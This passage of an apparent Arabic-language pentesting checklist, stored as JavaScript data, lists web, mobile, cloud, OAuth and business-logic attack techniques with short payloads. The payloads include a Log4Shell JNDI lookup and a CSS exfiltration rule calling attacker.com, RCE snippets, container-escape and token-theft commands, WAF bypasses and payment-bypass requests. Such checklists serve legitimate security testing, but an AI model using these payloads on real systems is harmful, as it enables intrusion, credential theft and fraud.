{id:'ss_08',name:'Java Deserialization — RCE',sev:'critical',tags:['deserialization','java','rce'],desc:'Java deserialization → RCE',detail:`<ul><li>استخدم ysoserial للـ gadget chains</li><li>جرب مع: Commons Collections, Spring, Hibernate</li></ul>`},
{id:'ss_09',name:'Python Pickle Deserialization',sev:'critical',tags:['deserialization','python','rce'],desc:'Python pickle deserialization → RCE',detail:`<ul><li>حقن malicious pickle object</li><li><code>import os; os.system('id')</code></li></ul>`},
{id:'ss_10',name:'Node.js Prototype Pollution',sev:'critical',tags:['prototype-pollution','nodejs','rce'],desc:'Prototype pollution في Node.js',detail:`<ul><li><code>?__proto__[admin]=true</code></li><li><code>constructor[prototype][admin]=true</code></li><li>يمكن يؤدي لـ RCE في بعض الـ gadget chains</li></ul>`},
{id:'ss_11',name:'Log4Shell — Log4j RCE',sev:'critical',tags:['log4j','rce','cve'],desc:'Log4Shell CVE-2021-44228',detail:`<ul><li>جرب: <code>&#36;{jndi:ldap://attacker.com/a}</code> في أي input</li><li>في: User-Agent, X-Forwarded-For, username</li></ul>`},
{id:'ss_12',name:'Spring4Shell — Spring RCE',sev:'critical',tags:['spring','rce','cve'],desc:'Spring4Shell CVE-2022-22965',detail:`<ul><li>Content-Type: application/x-www-form-urlencoded</li><li>class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25{prefix}i</li></ul>`},
{id:'ss_13',name:'OGNL Injection — Struts2 RCE',sev:'critical',tags:['ognl','struts','rce'],desc:'OGNL injection في Apache Struts2',detail:`<ul><li>في Content-Type أو parameters: <code>%{7*7}</code></li><li>استهدف معروف CVEs: CVE-2017-5638</li></ul>`},
{id:'ss_14',name:'EL Injection — JSP',sev:'critical',tags:['el','jsp','rce'],desc:'EL injection في JSP pages',detail:`<ul><li>جرب في الـ input: <code>&#36;{Runtime.getRuntime().exec('id')}</code></li></ul>`},
{id:'ss_15',name:'SSTI Detection — Polyglot',sev:'high',tags:['ssti','detection'],desc:'Polyglot payload للـ SSTI detection',detail:`<ul><li><code>&#36;{{<%[%'"}}%\.</code></li><li>هذا الـ payload بيتعرف على أغلب الـ template engines</li></ul>`}
]}
,{id:'mobile',title:'Mobile App Attacks',icon:'📱',color:'#0f766e',items:[
{id:'mob01',name:'APK Analysis — Hardcoded Credentials',sev:'critical',tags:['mobile','apk','secrets'],desc:'Hardcoded credentials في الـ APK',detail:`<ul><li>apktool d app.apk</li><li>grep -r 'password\|api_key\|secret' ./smali</li><li>شوف: res/values/strings.xml</li></ul>`},
{id:'mob02',name:'Certificate Pinning Bypass — Frida',sev:'high',tags:['mobile','ssl-pinning'],desc:'تجاوز SSL pinning بـ Frida',detail:`<ul><li>استخدم: objection -g com.app explore</li><li>android sslpinning disable</li></ul>`},
{id:'mob03',name:'Deep Link Hijacking',sev:'high',tags:['mobile','deep-link'],desc:'اختطاف الـ deep links',detail:`<ul><li>الـ deep links ممكن تفتح في apps تانية</li><li>سجل app بنفس الـ deep link scheme</li></ul>`},
{id:'mob04',name:'Android Intent Injection',sev:'high',tags:['mobile','android','injection'],desc:'حقن malicious intents',detail:`<ul><li>بعض الـ apps بتعالج intents من خارج بدون validation</li><li>ممكن تتحكم في الـ app behavior</li></ul>`},
{id:'mob05',name:'iOS URL Scheme Hijacking',sev:'high',tags:['mobile','ios','deep-link'],desc:'اختطاف iOS URL schemes',detail:`<ul><li>iOS بيسمح لأي app يسجل أي URL scheme</li><li>سجل app بنفس الـ scheme = تستلم البيانات</li></ul>`},
{id:'mob06',name:'Insecure Data Storage — SharedPreferences',sev:'high',tags:['mobile','android','storage'],desc:'بيانات حساسة في SharedPreferences',detail:`<ul><li>adb shell cat /data/data/com.app/shared_prefs/*.xml</li><li>دور على: passwords, tokens, keys</li></ul>`},
{id:'mob07',name:'Insecure Data Storage — NSUserDefaults',sev:'high',tags:['mobile','ios','storage'],desc:'بيانات حساسة في NSUserDefaults',detail:`<ul><li>بيانات في NSUserDefaults = accessible بدون encryption</li></ul>`},
{id:'mob08',name:'Cleartext Traffic',sev:'high',tags:['mobile','https'],desc:'الـ app بيبعت بيانات بدون encryption',detail:`<ul><li>استخدم mitmproxy أو Burp</li><li>شوف HTTP traffic</li></ul>`},
{id:'mob09',name:'Exported Android Activity',sev:'critical',tags:['mobile','android','bac'],desc:'Activities exported بدون permission',detail:`<ul><li><code>adb shell am start -n com.app/.AdminActivity</code></li><li>Activities مع android:exported=true</li></ul>`},
{id:'mob10',name:'Android Content Provider — SQL Injection',sev:'critical',tags:['mobile','android','sqli'],desc:'SQL injection في Content Providers',detail:`<ul><li><code>adb shell content query --uri content://com.app.provider/users</code></li><li>جرب SQL injection في الـ query</li></ul>`},
{id:'mob12',name:'Mobile API — No Certificate Validation',sev:'critical',tags:['mobile','https','mitm'],desc:'الـ app مش بيتحقق من الـ certificate',detail:`<ul><li>استخدم Burp مع self-signed cert</li><li>لو الـ app بيقبل = no certificate validation</li></ul>`}
]}
,{id:'cloud2',title:'Cloud Security — Deep Dive',icon:'⚡',color:'#0369a1',items:[
{id:'cld01',name:'AWS — S3 Presigned URL Abuse',sev:'high',tags:['aws','s3','presigned'],desc:'استغلال S3 presigned URLs',detail:`<ul><li>الـ presigned URLs مش بتتحقق من الـ user identity</li><li>لو URL leaked = أي حد يقدر يستخدمه</li></ul>`},
{id:'cld02',name:'AWS — SQS/SNS Message Injection',sev:'high',tags:['aws','sqs','injection'],desc:'حقن messages في SQS/SNS queues',detail:`<ul><li>لو عندك write access لـ SQS = حقن malicious messages</li><li>الـ messages بتتعالج من consumers تانيين</li></ul>`},
{id:'cld03',name:'AWS — Lambda Function URL Exposure',sev:'critical',tags:['aws','lambda'],desc:'Lambda function URLs بدون auth',detail:`<ul><li><code>GET https://xyz.lambda-url.us-east-1.on.aws/</code></li><li>بدون auth = accessible للجميع</li></ul>`},
{id:'cld04',name:'AWS — API Gateway — Missing Auth',sev:'critical',tags:['aws','api-gateway'],desc:'API Gateway endpoints بدون authentication',detail:`<ul><li>جرب كل الـ endpoints بدون Authorization header</li></ul>`},
{id:'cld05',name:'GCP — Cloud Storage Bucket Misconfiguration',sev:'critical',tags:['gcp','storage'],desc:'GCP buckets public',detail:`<ul><li><code>curl https://storage.googleapis.com/bucket-name/</code></li><li>لو بترجع file list = public</li></ul>`},
{id:'cld06',name:'GCP — Workload Identity Federation Abuse',sev:'critical',tags:['gcp','iam'],desc:'استغلال Workload Identity Federation',detail:`<ul><li>SSRF → GCP metadata → service account token</li><li>استخدم لـ privilege escalation</li></ul>`},
{id:'cld07',name:'Azure — Storage Account SAS Token Abuse',sev:'high',tags:['azure','storage'],desc:'استغلال SAS tokens',detail:`<ul><li>SAS tokens ممكن تكون leaked في URLs أو logs</li><li>استخدمها للوصول لـ storage</li></ul>`},
{id:'cld08',name:'Azure — AD Token Theft via SSRF',sev:'critical',tags:['azure','ssrf','ato'],desc:'SSRF لـ Azure IMDS → AD token',detail:`<ul><li><code>http://169.254.169.254/metadata/identity/oauth2/token</code></li><li>استخدم الـ token للوصول لـ Azure AD</li></ul>`},
{id:'cld09',name:'Kubernetes — Pod Escape via Privileged Container',sev:'critical',tags:['kubernetes','escape'],desc:'Escape من الـ container للـ host',detail:`<ul><li>لو الـ pod privileged: mount الـ host filesystem</li><li><code>nsenter --target 1 --mount --uts --ipc --net --pid</code></li></ul>`},
{id:'cld10',name:'Kubernetes — Service Account Token Theft',sev:'critical',tags:['kubernetes','auth'],desc:'سرقة service account token من الـ pod',detail:`<ul><li>الـ token في: <code>/var/run/secrets/kubernetes.io/serviceaccount/token</code></li><li>استخدمه لـ API calls</li></ul>`},
{id:'cld11',name:'CI/CD — Pipeline Injection via PR',sev:'critical',tags:['cicd','rce'],desc:'حقن commands في الـ CI/CD pipeline عبر PR',detail:`<ul><li>في PR body أو branch names: حط CI/CD commands</li><li>بعض الـ pipelines بتنفذ الـ PR content</li></ul>`},
{id:'cld12',name:'Docker — Container Escape via Volume Mount',sev:'critical',tags:['docker','escape'],desc:'Container escape via volume mount',detail:`<ul><li>لو الـ Docker socket مـ mount: <code>/var/run/docker.sock</code></li><li>ممكن تعمل containers جديدة مع host access</li></ul>`}
]}
,{id:'bypass',title:'WAF & Filter Bypass Techniques',icon:'🛡️',color:'#92400e',items:[
{id:'bp01',name:'WAF Bypass — Case Variation',sev:'high',tags:['waf','bypass'],desc:'تغيير case لتجاوز الـ WAF',detail:`<ul><li><code>SeLeCt</code> بدل <code>SELECT</code></li><li><code>ScRiPt</code> بدل <code>script</code></li></ul>`},
{id:'bp02',name:'WAF Bypass — Comment Injection in SQL',sev:'high',tags:['waf','bypass','sqli'],desc:'استخدام comments في SQL لتجاوز الـ WAF',detail:`<ul><li><code>SE/**/LECT</code></li><li><code>UN/**/ION</code></li><li><code>/*!SELECT*/</code></li></ul>`},
{id:'bp03',name:'WAF Bypass — URL Double Encoding',sev:'high',tags:['waf','bypass','encoding'],desc:'Double URL encoding',detail:`<ul><li><code>%252e%252e%252f</code> بدل <code>../</code></li><li><code>%2527</code> بدل <code>'</code></li></ul>`},
{id:'bp04',name:'WAF Bypass — Unicode Encoding',sev:'high',tags:['waf','bypass','unicode'],desc:'Unicode encoding لتجاوز الـ WAF',detail:`<ul><li><code>\u003cscript\u003e</code></li><li><code>\x3cscript\x3e</code></li></ul>`},
{id:'bp05',name:'WAF Bypass — Null Bytes',sev:'high',tags:['waf','bypass'],desc:'استخدام null bytes',detail:`<ul><li><code>%00</code> قبل أو بعد الـ payload</li><li>بعض الـ WAFs بتوقف الـ inspection عند الـ null byte</li></ul>`},
{id:'bp06',name:'WAF Bypass — HTTP Parameter Pollution',sev:'high',tags:['waf','bypass','hpp'],desc:'HPP لتجاوز الـ WAF',detail:`<ul><li><code>param=value1&amp;param=PAYLOAD</code></li><li>الـ WAF بيفحص الأول والـ app بيستخدم الأخير</li></ul>`},
{id:'bp07',name:'WAF Bypass — Chunked Transfer Encoding',sev:'high',tags:['waf','bypass','smuggling'],desc:'استخدام chunked encoding لتجاوز الـ WAF',detail:`<ul><li>الـ WAF ممكن ما يعالجش الـ chunked body صح</li><li>الـ backend بيعالجه كامل</li></ul>`},
{id:'bp08',name:'WAF Bypass — Content-Type Manipulation',sev:'high',tags:['waf','bypass','content-type'],desc:'تغيير Content-Type لتجاوز الـ WAF',detail:`<ul><li>غير من application/json لـ text/plain</li><li>غير من POST لـ PUT</li></ul>`},
{id:'bp09',name:'WAF Bypass — Request Fragmentation',sev:'high',tags:['waf','bypass'],desc:'تقسيم الـ request لـ fragments',detail:`<ul><li>بعض الـ WAFs ما بتجمعش الـ fragments</li><li>الـ backend بيجمعهم ويعالج الـ complete payload</li></ul>`},
{id:'bp10',name:'WAF Bypass — JSON Unicode Escaping',sev:'medium',tags:['waf','bypass','json'],desc:'Unicode escaping في JSON',detail:`<ul><li><code>{"a":"\u003cscript\u003e"}</code></li><li>الـ JSON parser بيفك الـ unicode = XSS</li></ul>`},
{id:'bp11',name:'Filter Bypass — Nested Tags',sev:'high',tags:['xss','bypass','filter'],desc:'Nested tags لتجاوز الـ XSS filter',detail:`<ul><li><code>&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;</code></li><li>الـ filter بيشيل script tags بيفضل script آخر</li></ul>`},
{id:'bp12',name:'Filter Bypass — HTML Entities',sev:'high',tags:['xss','bypass','encoding'],desc:'HTML entities لتجاوز الـ XSS filter',detail:`<ul><li><code>&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;</code></li><li>بعض الـ filters ما بتعملش decode للـ entities قبل الـ check</li></ul>`},
{id:'bp13',name:'IP Whitelist Bypass — X-Originating-IP',sev:'high',tags:['bypass','ip-restriction'],desc:'تجاوز IP whitelist بـ headers',detail:`<ul><li><code>X-Originating-IP: 127.0.0.1</code></li><li><code>X-Remote-IP: 127.0.0.1</code></li><li><code>X-Remote-Addr: 127.0.0.1</code></li></ul>`},
{id:'bp14',name:'Rate Limit Bypass — Account Switching',sev:'high',tags:['bypass','rate-limit'],desc:'تجاوز rate limit بتبديل accounts',detail:`<ul><li>الـ rate limit على الـ account مش الـ IP</li><li>استخدم accounts مختلفة</li></ul>`},
{id:'bp15',name:'Rate Limit Bypass — Timing Attack',sev:'medium',tags:['bypass','rate-limit','timing'],desc:'إرسال requests بـ timing محسوب',detail:`<ul><li>إرسال requests بـ intervals متحسبة</li><li>تجنب الـ rate limit window</li></ul>`}
]}
,{id:'privesc',title:'Privilege Escalation Techniques',icon:'⬆️',color:'#7c3aed',items:[
{id:'pe01',name:'Horizontal → Vertical Escalation',sev:'critical',tags:['privesc','idor'],desc:'IDOR بيوصلك لـ admin account ثم privesc',detail:`<ul><li>IDOR للوصول لـ admin user account</li><li>admin account بيديك access لكل الـ features</li></ul>`},
{id:'pe02',name:'Role Manipulation via Cookie',sev:'critical',tags:['privesc','cookie'],desc:'تغيير الـ role في cookie',detail:`<ul><li><code>role=user</code> → <code>role=admin</code></li><li><code>account_type=free</code> → <code>account_type=enterprise</code></li></ul>`},
{id:'pe03',name:'Admin Feature Exposed to Regular Users',sev:'critical',tags:['privesc','bac'],desc:'Admin features accessible للـ regular users',detail:`<ul><li>جرب كل admin endpoints بـ user token</li><li>الـ UI بيخفيهم بس الـ API مفتوحة</li></ul>`},
{id:'pe04',name:'Privilege Escalation via Mass Assignment',sev:'critical',tags:['privesc','mass-assignment'],desc:'إضافة role في الـ profile update',detail:`<ul><li><code>PUT /api/profile {"name":"x","role":"admin"}</code></li></ul>`},
{id:'pe05',name:'Super Admin via Tenant Admin',sev:'critical',tags:['privesc','multi-tenancy'],desc:'Tenant admin بيوصل لـ super admin',detail:`<ul><li>جرب: /api/superadmin/ من tenant admin account</li></ul>`},
{id:'pe06',name:'Escalation via Password Change for Admin',sev:'critical',tags:['privesc','idor'],desc:'IDOR على password change لتغيير باسورد الـ admin',detail:`<ul><li><code>PUT /users/1/password {"password":"new_pass"}</code></li><li>ID 1 غالباً admin</li></ul>`},
{id:'pe07',name:'Escalation via Group/Team Membership',sev:'high',tags:['privesc','groups'],desc:'الانضمام لـ admin groups بدون permission',detail:`<ul><li><code>POST /groups/admin/members {"user_id":me}</code></li><li>جرب IDOR على group membership</li></ul>`},
{id:'pe08',name:'JWT Role Manipulation',sev:'critical',tags:['privesc','jwt'],desc:'تغيير الـ role في الـ JWT payload',detail:`<ul><li>decode الـ JWT</li><li>غير: <code>"role":"admin"</code></li><li>جرب algorithm confusion لإعادة التوقيع</li></ul>`},
{id:'pe09',name:'GraphQL Mutation for Role Change',sev:'critical',tags:['privesc','graphql'],desc:'GraphQL mutation لتغيير الـ role',detail:`<ul><li><code>mutation { updateUserRole(userId: X, role: ADMIN) }</code></li></ul>`},
{id:'pe10',name:'Escalation via Forgotten Admin Setup Endpoint',sev:'critical',tags:['privesc','forced-browsing'],desc:'Admin setup endpoint لسه accessible',detail:`<ul><li>جرب: /setup, /install, /first-run, /admin/setup</li><li>بعض الـ apps ما بتحميش الـ setup endpoints بعد الـ installation</li></ul>`}
]}
,{id:'misc',title:'Miscellaneous Advanced',icon:'💎',color:'#be185d',items:[
{id:'ms01',name:'HTTP Desync — Browser-Powered Request Smuggling',sev:'critical',tags:['smuggling','browser'],desc:'استغلال request smuggling عبر browser',detail:`<ul><li>بعض الـ smuggling attacks ممكن تتنفذ عبر browser</li><li>يشتغل مع HTTPS connections</li></ul>`},
{id:'ms02',name:'Web Sockets — Lack of Origin Check',sev:'critical',tags:['websocket','csrf'],desc:'WebSocket بدون Origin check = CSRF',detail:`<ul><li><code>new WebSocket('wss://target.com/ws')</code> من evil.com</li><li>لو نجح = CSRF على WebSocket</li></ul>`},
{id:'ms03',name:'Prototype Pollution → RCE',sev:'critical',tags:['prototype-pollution','rce'],desc:'Prototype pollution في server-side JS',detail:`<ul><li><code>?__proto__[admin]=true</code></li><li>في بعض الـ apps يمكن يؤدي لـ RCE عبر gadget chains</li></ul>`},
{id:'ms04',name:'DNS Rebinding Attack',sev:'critical',tags:['dns-rebinding','ssrf'],desc:'DNS rebinding لتجاوز SOP',detail:`<ul><li>أنشئ domain بـ TTL صغير جداً</li><li>أول resolve = external IP</li><li>تاني resolve = internal IP</li></ul>`},
{id:'ms05',name:'Content Sniffing — MIME Type Confusion',sev:'high',tags:['mime-type','xss'],desc:'الـ browser بيـ sniff الـ content type',detail:`<ul><li>ارفع file بـ Content-Type: text/plain بس بيحتوي على HTML/JS</li><li>IE وبعض الـ browsers بيـ sniff = XSS</li></ul>`},
{id:'ms07',name:'HTTP/2 Server Push — Sensitive Data',sev:'high',tags:['http2','info-disclosure'],desc:'الـ server بيعمل push لـ sensitive data',detail:`<ul><li>شوف HTTP/2 PUSH_PROMISE frames في Burp</li><li>هل الـ pushed resources بيحتوي على sensitive data؟</li></ul>`},
{id:'ms08',name:'Cross-Window/Frame Communication Abuse',sev:'high',tags:['postmessage','xss'],desc:'استغلال postMessage بدون origin check',detail:`<ul><li><code>window.addEventListener('message', handler)</code></li><li>لو مفيش origin check = ابعت أي message</li></ul>`},
{id:'ms09',name:'Insecure File Permissions — Config Files',sev:'high',tags:['misconfiguration','secrets'],desc:'ملفات configuration accessible',detail:`<ul><li>جرب: /config.json, /settings.json, /app.config</li><li>دور على: database credentials, API keys</li></ul>`},
{id:'ms10',name:'Server-Side Redirect — SSRF via Location Header',sev:'high',tags:['ssrf','redirect'],desc:'استغلال server-side redirects للـ SSRF',detail:`<ul><li>جرب endpoints بتعمل redirect</li><li>لو الـ Location header بيتـ follow server-side = SSRF</li></ul>`},
{id:'ms11',name:'Type Confusion — String vs Array',sev:'high',tags:['input-validation','logic-flaw'],desc:'إرسال array بدل string أو العكس',detail:`<ul><li>بدل <code>"email":"x@x.com"</code> ابعت <code>"email":["x@x.com","evil@x.com"]</code></li><li>بعض الـ frameworks بتعالج الاتنين بشكل مختلف</li></ul>`},
{id:'ms12',name:'Integer Overflow in Financial Calculations',sev:'critical',tags:['integer-overflow','financial'],desc:'Integer overflow في الـ financial logic',detail:`<ul><li><code>"amount":9999999999999999</code></li><li>في بعض الـ languages = overflow = negative number</li></ul>`},
{id:'ms13',name:'Race Condition — TOCTOU on File System',sev:'high',tags:['race-condition','file-system'],desc:'TOCTOU على الـ file system',detail:`<ul><li>الـ check والـ use مش atomic</li><li>في الـ window: استبدل الـ file</li></ul>`},
{id:'ms14',name:'Server-Sent Events — CSRF',sev:'high',tags:['sse','csrf'],desc:'Server-Sent Events بدون CSRF protection',detail:`<ul><li><code>new EventSource('https://target.com/events')</code> من evil.com</li><li>استخدم لـ CSRF أو data theft</li></ul>`},
{id:'ms15',name:'Font/CSS Injection — Data Exfiltration',sev:'medium',tags:['css','injection','data-exfil'],desc:'استخدام CSS لسرقة data',detail:`<ul><li><code>input[value^="a"] { background: url(https://attacker.com/?a) }</code></li><li>يشتغل لسرقة CSRF tokens أو sensitive values</li></ul>`}
]}
,{id:'oauth2',title:'OAuth Advanced Attacks',icon:'🔑',color:'#6d28d9',items:[
{id:'oa2_01',name:'OAuth — Device Code Phishing',sev:'high',tags:['oauth','phishing'],desc:'إجبار الـ victim على تفويض device code',detail:`<ul><li>اطلب device code من الـ OAuth provider</li><li>ابعت الـ user code للـ victim مع link</li><li>لو الـ victim يدخل الـ code = أنت عندك access</li></ul>`},
{id:'oa2_02',name:'OAuth — Token Leakage via Referrer in SPA',sev:'high',tags:['oauth','spa','token-leakage'],desc:'Token في URL fragment في SPA apps',detail:`<ul><li>الـ SPA apps ممكن تـ expose الـ token في URL</li><li>تـ log في browser history وanalytics</li></ul>`},
{id:'oa2_03',name:'OAuth — Forced Login Attack',sev:'high',tags:['oauth','csrf'],desc:'إجبار الـ victim على إعادة authorization',detail:`<ul><li>ابعت fresh OAuth URL للـ victim</li><li>لو الـ victim يـ authorize = تحصل على fresh code</li></ul>`},
{id:'oa2_04',name:'OAuth — Replay Authorization Code',sev:'high',tags:['oauth','replay'],desc:'إعادة استخدام authorization code',detail:`<ul><li>احتفظ بـ code قبل الـ exchange</li><li>جرب استخدامه مرة ثانية</li></ul>`},
{id:'oa2_05',name:'OAuth — Access Token Injection',sev:'critical',tags:['oauth','injection','ato'],desc:'حقن access token من provider تاني',detail:`<ul><li>جرب استخدام token من app تاني</li><li>بعض الـ apps بتقبل tokens من أي provider</li></ul>`},
{id:'oa2_06',name:'OAuth — Insecure Client Secret',sev:'critical',tags:['oauth','client-secret'],desc:'الـ client secret مكشوف',detail:`<ul><li>دور في: JS files, mobile apps, public repos</li><li>استخدمه لـ token forgery</li></ul>`},
{id:'oa2_07',name:'OAuth — Missing Token Expiry Validation',sev:'high',tags:['oauth','expiry'],desc:'الـ app مش بيتحقق من الـ token expiry',detail:`<ul><li>استخدم expired access token</li><li>لو بيشتغل = مش بيتحقق من الـ expiry</li></ul>`},
{id:'oa2_08',name:'OAuth — Insufficient Redirect URI Validation',sev:'critical',tags:['oauth','redirect'],desc:'الـ redirect URI validation ضعيفة',detail:`<ul><li>جرب: add extra path after valid URI</li><li>جرب: URL fragments</li><li>جرب: query parameters added to valid URI</li></ul>`},
{id:'oa2_09',name:'OAuth — Cross-Site Request Forgery on Authorization',sev:'critical',tags:['oauth','csrf','ato'],desc:'CSRF على الـ authorization endpoint',detail:`<ul><li>مفيش state أو weak state</li><li>ابعت authorization request للـ victim</li></ul>`},
{id:'oa2_10',name:'OAuth — Token Scope Downgrade Attack',sev:'high',tags:['oauth','scope'],desc:'تقليل الـ scope في الـ token exchange',detail:`<ul><li>في الـ token exchange: حط scope أصغر</li><li>بعض الـ servers بيعطوا full scope</li></ul>`}
]}
,{id:'idor2',title:'IDOR — Edge Cases',icon:'🗂️',color:'#b45309',items:[
{id:'id2_01',name:'IDOR — GraphQL Node ID Manipulation',sev:'high',tags:['idor','graphql'],desc:'الـ GraphQL node IDs قابلة للـ manipulation',detail:`<ul><li>decode الـ base64 node ID</li><li>غير الـ type أو ID</li><li><code>VXNlcjox</code> = <code>User:1</code></li></ul>`},
{id:'id2_02',name:'IDOR — via JSON Path Manipulation',sev:'high',tags:['idor','json'],desc:'تغيير JSON path للوصول لـ data تاني',detail:`<ul><li><code>{"user.id": "victim_id"}</code></li><li>جرب: nested paths, array indices</li></ul>`},
{id:'id2_04',name:'IDOR — via HTTP Range Header',sev:'high',tags:['idor','headers','file-download'],desc:'استخدام Range header لقراءة ملفات users تانيين',detail:`<ul><li><code>Range: bytes=0-1000</code></li><li>مع IDOR على file ID = جزء من الملف</li></ul>`},
{id:'id2_05',name:'IDOR — Timestamp-based Resource IDs',sev:'high',tags:['idor','timestamp'],desc:'الـ resource IDs بتعتمد على timestamp',detail:`<ul><li>لو الـ ID = Unix timestamp = predictable</li><li>جرب IDs حول وقت إنشاء account الـ victim</li></ul>`},
{id:'id2_07',name:'IDOR — Account Merge via Email',sev:'critical',tags:['idor','account-merge'],desc:'دمج accounts عبر email manipulation',detail:`<ul><li>غير الـ email لـ email account آخر</li><li>لو الـ app يدمج = access</li></ul>`},
{id:'id2_08',name:'IDOR — via Cache Key Collision',sev:'high',tags:['idor','cache'],desc:'الـ cache key collision بيسمح بـ cross-user data access',detail:`<ul><li>نفس الـ cache key لـ users مختلفين</li><li>الـ cache ممكن يرجع data من user تاني</li></ul>`},
{id:'id2_09',name:'IDOR — in Search Index',sev:'high',tags:['idor','search'],desc:'الـ search index بيحتوي على private documents',detail:`<ul><li>Search بـ unique terms من private documents</li><li>لو الـ results بتظهر = private data indexed</li></ul>`},
{id:'id2_10',name:'IDOR — via File Hash',sev:'high',tags:['idor','file'],desc:'الـ file hash predictable أو مشترك',detail:`<ul><li>لو ملفين لنفس المحتوى عندهم نفس الـ hash</li><li>ملف private = ممكن يتوصله بـ hash من ملف public مطابق</li></ul>`}
]}
,{id:'infodisc',title:'Information Disclosure — Advanced',icon:'🕵️',color:'#0369a1',items:[
{id:'id_01',name:'Exposed Actuator Endpoints — Spring Boot',sev:'critical',tags:['info-disclosure','spring'],desc:'Spring Boot Actuator endpoints exposed',detail:`<ul><li>جرب: /actuator/env, /actuator/dump, /actuator/heapdump</li><li>/actuator/trace, /actuator/mappings</li><li>/actuator/beans, /actuator/conditions</li></ul>`},
{id:'id_03',name:'Error Message — Database Schema Exposure',sev:'high',tags:['info-disclosure','sqli'],desc:'الـ error messages بتكشف DB schema',detail:`<ul><li>جرب: single quote في inputs</li><li>SQL error = table names, column names, DB type</li></ul>`},
,
{id:'id_09',name:'WSDL Exposure — SOAP Service Schema',sev:'high',tags:['info-disclosure','soap'],desc:'WSDL file بيكشف كل الـ SOAP service schema',detail:`<ul><li>جرب: ?wsdl, ?WSDL في SOAP endpoints</li><li>/service?wsdl</li></ul>`},
{id:'id_12',name:'CloudFront/CDN Origin IP Disclosure',sev:'high',tags:['info-disclosure','cdn'],desc:'اكتشاف الـ origin IP خلف الـ CDN',detail:`<ul><li>استخدم: censys.io, shodan للبحث عن origin</li><li>ابحث في: DNS history, SSL cert history</li><li>MX records ممكن تكشف الـ origin IP</li></ul>`},
{id:'id_13',name:'AWS S3 Bucket Name Enumeration',sev:'high',tags:['info-disclosure','aws','s3'],desc:'تخمين أسماء S3 buckets',detail:`<ul><li><code>company-backup.s3.amazonaws.com</code></li><li><code>company-dev.s3.amazonaws.com</code></li><li><code>company-staging.s3.amazonaws.com</code></li></ul>`},
{id:'id_15',name:'API Documentation — Sensitive Endpoint Disclosure',sev:'high',tags:['info-disclosure','api'],desc:'API docs بتحتوي على sensitive endpoint descriptions',detail:`<ul><li>شوف: /api/docs, /api/swagger, /api/redoc</li><li>دور على: admin, internal, deprecated endpoints</li></ul>`}
]}
,{id:'bizlogic2',title:'Business Logic — Advanced Edge Cases',icon:'🎯',color:'#065f46',items:[
{id:'bl2_01',name:'Logic Flaw — Negative Transfer Amount',sev:'critical',tags:['business-logic','financial'],desc:'Transfer بـ negative amount = سرقة من الـ recipient',detail:`<ul><li><code>POST /transfer {"to":"victim","amount":-100}</code></li><li>لو الـ app ما بيتحققش من الـ sign = victim بيخسر 100</li></ul>`},
{id:'bl2_02',name:'Logic Flaw — Free Upgrade via Downgrade',sev:'high',tags:['business-logic','subscription'],desc:'Downgrade ثم Upgrade في نفس الوقت = مجاناً',detail:`<ul><li>Race condition بين downgrade وupgrade</li><li>الـ app ممكن يعمل upgrade بدون charge</li></ul>`},
{id:'bl2_03',name:'Logic Flaw — Return Fraud',sev:'critical',tags:['business-logic','financial'],desc:'Return item مش مشتري',detail:`<ul><li>جرب return item بـ order ID من user تاني</li><li>IDOR على return endpoint</li></ul>`},
{id:'bl2_04',name:'Logic Flaw — Multi-Currency Arbitrage',sev:'critical',tags:['business-logic','financial'],desc:'استغلال exchange rate inconsistency',detail:`<ul><li>Convert: USD → BTC → USD</li><li>لو الـ rates مش متزامنة = profit</li></ul>`},
{id:'bl2_05',name:'Logic Flaw — Gift Card Stacking',sev:'high',tags:['business-logic','financial'],desc:'استخدام gift cards بشكل متكرر',detail:`<ul><li>هل ممكن تستخدم نفس الـ gift card كود مرتين؟</li><li>Race condition على الـ redemption</li></ul>`},
{id:'bl2_06',name:'Logic Flaw — Cancel Order After Delivery',sev:'high',tags:['business-logic','financial'],desc:'إلغاء الطلب بعد الاستلام',detail:`<ul><li>اطلب item → استلمه → اطلب cancellation</li><li>هل الـ app بيسترجع الفلوس بدون الـ item؟</li></ul>`},
{id:'bl2_07',name:'Logic Flaw — Double Refund',sev:'critical',tags:['business-logic','financial'],desc:'استرداد نفس الطلب مرتين',detail:`<ul><li>Race condition على الـ refund endpoint</li><li>ابعت 2 refund requests في parallel</li></ul>`},
{id:'bl2_08',name:'Logic Flaw — Free Subscription via Trial Cycling',sev:'high',tags:['business-logic','subscription'],desc:'تجديد الـ trial بشكل دوري',detail:`<ul><li>احذف الـ credit card → trial يتجدد</li><li>غير الـ email → trial جديد</li></ul>`},
{id:'bl2_09',name:'Logic Flaw — Skip Email Verification',sev:'high',tags:['business-logic','email-verification'],desc:'تجاوز email verification',detail:`<ul><li>سجل → اعمل OAuth link → verification تلقائي</li><li>أو: ابعت request للـ API مباشرة</li></ul>`},
{id:'bl2_10',name:'Logic Flaw — Inventory Race Condition',sev:'high',tags:['business-logic','race-condition'],desc:'شراء item واحد مرتين في نفس الوقت',detail:`<ul><li>ابعت 2 purchase requests لنفس الـ item في parallel</li><li>لو الـ stock = 1 والاتنين نجحوا = ثغرة</li></ul>`},
{id:'bl2_11',name:'Logic Flaw — Expired Coupon Reactivation',sev:'high',tags:['business-logic','coupon'],desc:'إعادة تفعيل كوبون منتهي',detail:`<ul><li>IDOR على coupon management endpoint</li><li>غير expiry date لـ future date</li></ul>`},
{id:'bl2_12',name:'Logic Flaw — Unlimited Storage Abuse',sev:'medium',tags:['business-logic','storage'],desc:'رفع ملفات بدون حد على free plan',detail:`<ul><li>الـ free plan بيسمح بـ 5GB</li><li>هل الـ limit enforced server-side؟</li></ul>`},
{id:'bl2_13',name:'Logic Flaw — Account Linking Abuse',sev:'critical',tags:['business-logic','oauth'],desc:'ربط accounts بطريقة غير متوقعة',detail:`<ul><li>ربط OAuth account لـ email موجود = merge</li><li>ربط نفس الـ OAuth لأكتر من account</li></ul>`},
{id:'bl2_14',name:'Logic Flaw — Bypass Payment via API Manipulation',sev:'critical',tags:['business-logic','payment'],desc:'تغيير الـ payment status في الـ API',detail:`<ul><li><code>POST /orders/123/pay {"status":"paid"}</code></li><li>بدون فعل payment فعلي</li></ul>`},
{id:'bl2_15',name:'Logic Flaw — Feature Access After Account Suspension',sev:'high',tags:['business-logic','auth'],desc:'الوصول لـ features بعد تعليق الـ account',detail:`<ul><li>لو الـ app بيتحقق من الـ suspension في الـ login بس</li><li>الـ sessions القديمة لسه تشتغل</li></ul>`}
]}
